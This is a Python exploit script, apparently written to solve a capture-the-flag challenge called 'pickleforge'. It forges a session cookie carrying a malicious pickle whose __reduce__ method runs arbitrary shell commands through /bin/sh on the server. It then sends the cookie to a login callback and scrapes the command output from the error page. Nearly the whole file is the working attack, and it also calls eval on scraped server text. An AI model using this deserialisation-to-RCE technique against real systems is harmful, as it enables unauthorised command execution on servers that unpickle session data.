import pickle,requests,subprocess,base64,re,sys
from forge import make_cookie
from bs4 import BeautifulSoup
base='https://misc-pickleforge.challenges.bsides.shellmates.club'
state='IIIIIIIIIIIIIIII'
class R:
    def __init__(self,cmd): self.cmd=cmd
    def __reduce__(self): return (subprocess.check_output,(['/bin/sh','-c',self.cmd],))
def run(cmd):
    sess={'_permanent':True,'am_sso_csrf_token':state,'am_sso_flow_'+state:pickle.dumps(R(cmd))}
    c=make_cookie(sess)
    r=requests.get(base+'/login/callback',params={'code':'x','state':state},cookies={'session':c},timeout=30,allow_redirects=False)
    soup=BeautifulSoup(r.text,'html.parser'); txt=soup.get_text(' ',strip=True)
    m=re.search(r"unexpected oauth flow object: (.*?) Return to the museum", txt, re.S)
    if m:
        val=m.group(1)
        try:
            # val like b'...'
            return eval(val,{'__builtins__':{}})
        except Exception as e:
            return val.encode()
    return ('NO MATCH '+txt[:500]).encode()
if __name__=='__main__':
    out=run(sys.argv[1])
    sys.stdout.buffer.write(out)
